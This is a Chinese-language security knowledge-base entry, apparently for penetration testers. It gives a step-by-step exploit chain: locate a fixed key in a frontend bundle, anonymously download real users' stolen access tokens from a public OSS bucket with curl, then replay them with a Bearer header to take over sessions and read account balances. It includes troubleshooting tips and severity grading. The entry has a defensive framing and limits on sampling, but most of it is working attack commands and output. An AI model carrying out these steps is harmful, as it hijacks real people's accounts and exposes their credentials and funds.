# 公开读对象存储 → 外带 token 匿名读取 → 会话接管

## 一、原理与链条

1. 前端被植入/存在合法上报逻辑，把凭据写到同源上传接口：
   `POST /upload/file`，multipart 带 `file`（JSON 内容）+ `path=stolen/<name>_tok.txt`。
2. `/upload/file` 的存储后端是阿里云 OSS 桶，接口回显对象 URL：
   `https://<CDN>/stolen/<name>_tok.txt`。
3. 该桶 ACL 为「**禁止 ListObjects、允许 GetObject 匿名读**」——即桶不能被遍历，但只要知道 key 就能零鉴权下载。
4. 外带的 `accessToken` 是真实会话凭据，直接拿去打业务接口即可接管会话：
   `GET /user/my` + `Authorization: Bearer <token>` → 200 + `X-Uid`，返回用户资料与资产余额。

**关键点：这条链的“读点”发生在对象存储域，不在业务站。** 在业务站上找 `GET /upload/file?path=...` 一定失败（见 §4 阴性对照）。

## 二、前置条件

- 上传接口未做「只允许图片/只允许随机命名」的强约束，且 `path` 可由客户端指定（或服务端按固定名落盘）。
- 回显的 CDN/OSS 域名确认是该桶本身（响应带 `X-Oss-*` / `Server: Tengine`），不是回源站的反代。
- 桶的 GetObject 匿名可读；ListObjects 是否放行不影响本链（大多数情况下是 403，正好用来证明桶存在但不可枚举）。
- 前端脚本当前使用的 **key 是固定的**（`stolen/<name>_tok.txt`）。若脚本改为每次 `Date.now()+随机串` 命名，本链只能读到“正被访问的那一个”，且必须从前端 bundle 取当前命名规则。

## 三、复现步骤（全程无 Cookie / 无 Authorization）

### 0) 先定 key，不要瞎猜

```bash
curl -sk --noproxy '*' https://<TARGET>/ -o index.html
# 从 HTML 取主包地址，再拉包并找外带逻辑
grep -oE 'src="[^"]+\.js"' index.html
curl -sk --noproxy '*' -o app.js 'https://<CDN>/www/<buildid>/app.<hash>.js'
grep -noE "upload/file|append\('path'[^)]*\)|accessToken|stolen/[A-Za-z0-9_./-]+" app.js | head -40
```

判据：命中 `localStorage.getItem('accessToken')`（或等价读 token）、`POST /upload/file`、
`_fd.append('path','stolen/<name>_tok.txt')`，说明落点与 key 名是固定的。

> 这类站的前端包会多次改动，**必须按当前 HTML 引用的 hash 取包**，别用历史 hash。

### 1) 零鉴权读固定 key

```bash
curl -sS --noproxy '*' -D - 'https://<CDN>/stolen/<name>_tok.txt'
```

回显示例：

```
HTTP/1.1 200 OK
Server: Tengine
X-Oss-Object-Type: Normal
Last-Modified: ...
Content-Type: text/plain

{"t":"<REDACTED>","u":"https://<TARGET>/...?token=Bearer%20<REDACTED>",
 "ua":"...TokenPocket_Android","ts":1794267155882,"ref":""}
```

判据（需同时成立）：

- `200` 且响应头有 `X-Oss-Object-Type` / `Server: Tengine` → 直读对象存储成功；
- body 是可解析 JSON，含 32 位 hex 的 `t` 字段 → 这就是会话 token；
- `u` 字段常把 `Bearer` token 又拼进 URL，可交叉验证同一凭据。

### 2) 用 token 打业务接口，证会话接管

```bash
# 阳性：带 token
curl -sS -D - -H 'Authorization: Bearer <t>' 'https://<TARGET>/user/my'

# 阴性对照：不带 token，必须 401
curl -sS -o /dev/null -w '%{http_code}\n' 'https://<TARGET>/user/my'
```

阳性回显示例：

```
HTTP/1.1 200 OK
X-Uid: 38609045

{"id":"38609045","tenantId":"1","username":"<REDACTED>","email":"<REDACTED>",
 "admin":false,"coin":{"usdt":"37.93","nana":"...","bank":"..."}}
```

判据：

- `200` + `X-Uid` 与 body 的 `id` 一致 → token 与被读账户对齐，会话接管成立；
- body 含 `coin`/余额字段 → 同时具备资产读取能力（可继续做「见血」级对账）；
- 不带 token 是 `401` → 排除「接口本来就公开」的假阳性。

### 3) 证明可重复（同一固定 key 会被后一次访问覆盖）

隔一段时间再读同一 key，`t`/`ts`/`ua` 变化即说明桶里的文件被**持续**写入，读到的是“最近访问受害者”的活跃会话，而不是历史残档。

## 四、阴性 / 边界对照（一次性打掉，省得反复试）

```bash
curl -sS 'https://<CDN>/?prefix=stolen/'            # 403 <Code>AccessDenied</Code> "The bucket you access does not belong to you." → 不可列举
curl -sS -o /dev/null -w '%{http_code}\n' 'https://<CDN>/stolen/'   # 404 → 无目录索引
curl -sS 'https://<TARGET>/upload/file?path=stolen/<name>_tok.txt'  # 500 {"message":"Request method 'GET' not supported"} → 读取不在本站
```

结论：**只能按已知固定 key 逐个取**，无法批量枚举；随机命名的 key 不构成可利用面。

## 五、判级

| 观察 | 结论 |
|---|---|
| 桶 GetObject 匿名 200 + 内含可用 token + 业务接口 200/X-Uid | 会话接管成立 → **high**（单账户可被完全接管） |
| 抽样多个 token 均 `admin=false` | 只到「任意在线用户」级别，**未取得管理员**，不要写成后台失陷 |
| 桶同时可 ListObjects | 升 critical（批量全量凭据泄露），按泄露规模重估 |
| 桶仅写不读 / 读取需签名 | 本链不成立，止步 |

## 六、失败时的常见原因

1. **走本地代理**：CDN 返回代理错误页或 403，误判“不可读”。必须 `--noproxy '*'` 或换独立出口。
2. **去业务站找读点**：`/upload/file` 只接受 POST，GET 一律 500/405。读取在对象存储域。
3. **枚举随机 key**：`stolen/<name>_tok_<ts>_<rand>.txt` 这种命名无法枚举，且 ListObjects 403；只认前端当前写的那个固定 key。
4. **拼错路径层级**：常见 404 来自 `stolen/` 前缀拼错或多一层目录；先用 `Last-Modified` 存在与否判断。
5. **token 已轮换/登出**：`/user/my` 返回 401 或 `X-Uid` 缺失时，重新读一次最新 key，别急着判定链失效。
6. **把 200 的空对象当成功**：body 不是 JSON 或无 `t` 字段，说明该 key 只是占位/被清空。

## 七、安全边界

读到的是**真实用户凭据**。取样 1–2 枚证明有效性即停；不入库明文、不外传、不用于登录他人账户做写操作。取证只需保存响应头 + 脱敏后的 body 结构。

> 关联：前端的静态取证（恶意 IIFE、提现 `transferTo` 改道、控制开关）见知识库 `frontend-bundle-malicious-iife-token-exfil-withdraw-transfer`（该类条目的结论是「只做静态取证，不读 token 文件」）；本条目正是那一步往下走的利用侧证据。